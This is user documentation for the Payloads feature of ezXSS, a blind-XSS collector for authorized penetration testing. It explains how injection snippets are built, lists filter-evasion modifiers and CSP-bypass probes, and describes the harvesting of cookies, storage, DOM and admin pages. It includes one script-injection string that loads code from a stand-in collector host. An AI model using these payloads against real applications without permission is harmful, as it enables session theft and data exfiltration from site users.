# Payloads

A **payload** is an address on your collector that serves a piece of JavaScript and records whatever comes back as a [report](Reports). You create one, grab the injection snippet, drop it into a field on the app you are testing, and wait for it to fire.

> ezXSS is for **authorized** penetration testing, bug bounty, and security research. Only point a payload at an application you own or have explicit written permission to test.

## How it works

ezXSS is a blind-XSS collector. You host it, point a domain at it, and inject a small snippet into an input on the app you are testing. When that app later renders your input in a browser, the snippet loads your payload, harvests page data, and sends it back.

A payload is identified by a **domain** or **domain/path** on your collector:

```
c.example.com
c.example.com/a
shop.example.com
```

That identifier is the address on *your* collector, not the app you are testing. `c.example.com/a` and `c.example.com/b` are separate payloads; a bare-domain payload catches everything on that host that is not tied to a more specific path. Anything that matches no payload falls to [the catch-all](#the-catch-all).

![The payloads list](images/payloads-list.png)

## Creating a payload

Open **Payloads** to see everything you own or have been given access to. Click a row to edit it, or **Create payload** to add one.

Enter a **domain** or **domain/path** - lower-case, no scheme, no trailing slash, no spaces. Admins can also pick an **Owner** to create it for someone else. You land in the editor with the collect toggles seeded from the instance defaults.

## Building the injection snippet

At the top of the editor, the **Payload examples** card generates the exact snippet to drop into the field you are testing. Pick a **mode**, then a **vector**, then toggle any **modifiers**; the snippet updates live.

- **Run JS** - loads and executes the payload as a script. Needs the target page's `script-src` to allow loading from your collector.
- **No-JS probe** - fires a plain resource load (no script runs), for when `script-src` is locked but another CSP directive is open.

![The Run JS payload builder](images/payload-builder.png)

### Run JS vectors

Pick the vector that matches where your input lands:

- **Script / Image / SVG / details** - HTML-tag contexts. `details` fires on toggle, handy when `onload`/`onerror` are filtered.
- **jQuery** - pages that expose jQuery.
- **Vue** - client-side template injection.
- **Link URI** - an attribute that accepts a `javascript:` URI.
- **createElement / Plain JS** - raw JavaScript contexts.

### Modifiers

Modifiers show up only for the vectors they apply to:

- **Break out of attribute** (`">`) - closes an HTML attribute and tag you are injected inside, so your tag starts fresh.
- **Append opening tag** (`<x="`) - re-opens a tag so a trailing `">` already on the page does not break rendering. Only with *Break out of attribute*.
- **No spaces** - uses `/` where a space would go, for filters that strip spaces.
- **shortboost** - shortens the payload domain for length-limited injections.
- **Vue 2 / AngularJS** - switches to the Vue 2 / AngularJS gadget instead of the Vue 3 default.

For example, Script with *Break out of attribute* + *Append opening tag* + *No spaces*:

```html
"><script/src=//c.example.com></script><x="
```

### No-JS probe vectors

A no-JS probe fires a plain resource load at `//<identifier>?nj=<char>` so **no script runs**. There is one vector per CSP directive (img-src, style-src, media-src, font-src, frame-src, object-src, manifest-src, prefetch, connect-src, navigation), each firing through a different resource element.

Use one when `script-src` is locked but you suspect another directive is open. **Each probe that lands logs a real report**, flagged `No-JS probe - <directive>`, and goes through duplicate detection and alerts like any other fire.

![The No-JS probe builder](images/payload-nojs.png)

### Auto-pick vector

Short on time? **Auto-pick vector** opens a modal where you paste the target page's `Content-Security-Policy`. ezXSS parses it and opens the Run JS **Script** vector if a script can load, otherwise the best open no-JS directive. It also flags when `connect-src` is blocked but `img-src` is open, which is where the CSP-bypass beacons still carry data out.

### Payload tester

The **Payload tester** link appends `?_eztest` to the payload's URL and serves a safe diagnostic page that fires that exact payload against itself, so you can confirm your collector works - path payloads included.

## Collect: what the payload harvests

The **Collect** card chooses which fields the payload grabs, each mapping to a field on the report:

- **URL**, **IP address**, **Referer**, **User-agent**, **Origin**
- **Cookies** - `document.cookie` (non-`HttpOnly` only)
- **DOM** - the rendered page HTML
- **localStorage** / **sessionStorage**
- **Screenshot** - a client-side screenshot of the page
- **CSP data** - the page's Content-Security-Policy headers and meta tags

Toggles auto-save as a set. Anything an admin has disabled globally in [Configuration](Configuration) stays off no matter what the payload sets.

![The Collect card](images/payload-collect.png)

## Behaviour: persistent mode, spider, and beacons

The **Behaviour** card holds three settings. Each works only when the matching global switch is on **and** the payload owner holds the behaviour permission.

- **Persistent mode** - keeps a live session open so you can watch the affected page in real time and queue console commands. See [Sessions and persistent mode](Sessions-and-persistent-mode).
- **Page spider** - pulls extra same-origin pages, each submitted as its own report. **One level** walks the links on the current page; **Recursive** keeps following links from a hidden iframe. Spidered pages never trigger alerts (see [Reports](Reports)).
- **CSP-bypass beacons** - a fallback for when a Content-Security-Policy blocks the normal callback. The payload fires small resource requests across different channels; whichever arrive tell you which directives the target page permits, and the image and connect channels can carry partial data back. See [CSP beacons in Reports](Reports#csp-beacons-and-no-js-probes).

## Extract extra pages

Where the spider crawls automatically, **Extract extra pages** lets you name exact paths to fetch - handy for a known admin page, API route, or profile endpoint. The payload requests each path on the same origin and submits its contents as an extra report. A path must start with `/` and not contain `~`.

```
/admin
/account/settings
/api/me
```

## Allow / deny filters

Filters decide which **origins** a payload records, based on the origin of the incoming report:

- **Deny** - a report whose origin matches is dropped silently.
- **Allow** - if any allow entries exist, a report is kept only when its origin matches one.

Entries can be exact domains or wildcards (`*`):

```
app.target.test
*.target.test
```

With no filters, the payload collects from every origin. Filters apply only while the global filters switch is on and the owner holds the filters permission.

## Custom JavaScript and extensions

Two cards run your own code inside the payload:

- **Custom JS - before send** - runs in the page before the report is delivered.
- **Custom JS - after send** - runs after the report has been sent, for follow-up actions.

An admin can also set **global** custom JavaScript that runs for every payload; these fields add to it. The **Extensions** card lists every enabled extension - tick any to merge its code into this payload. See [Extensions](Extensions).

## Access, transfer, and delete

The editor toolbar offers, depending on your role:

- **Access** - share this payload and its reports with other users by username, with **View** or **Edit** access.
- **Transfer** *(admin only)* - reassign the payload to a different owner. Existing shares stay intact.
- **Delete** - removes the payload and its settings. **Captured reports are kept** and fall under the catch-all afterwards.

## The catch-all

Not every request matches a payload you created - for example the first time a new injection fires from a host you have not coupled yet. Instead of being lost, these are served by the **catch-all**, assembled from the instance default settings in [Configuration](Configuration): default collect toggles, global custom JavaScript, global extensions, and the beacon fallback when enabled. It has no extra pages, spider, or persistent mode, and is not an editable payload.

Reports tied to no payload are grouped under the admin-only **Catch-all (unassigned)** filter in [Reports](Reports) and [Sessions](Sessions-and-persistent-mode). When that group has results, the panel suggests creating a payload for those domains, or deleting the ones you do not need.
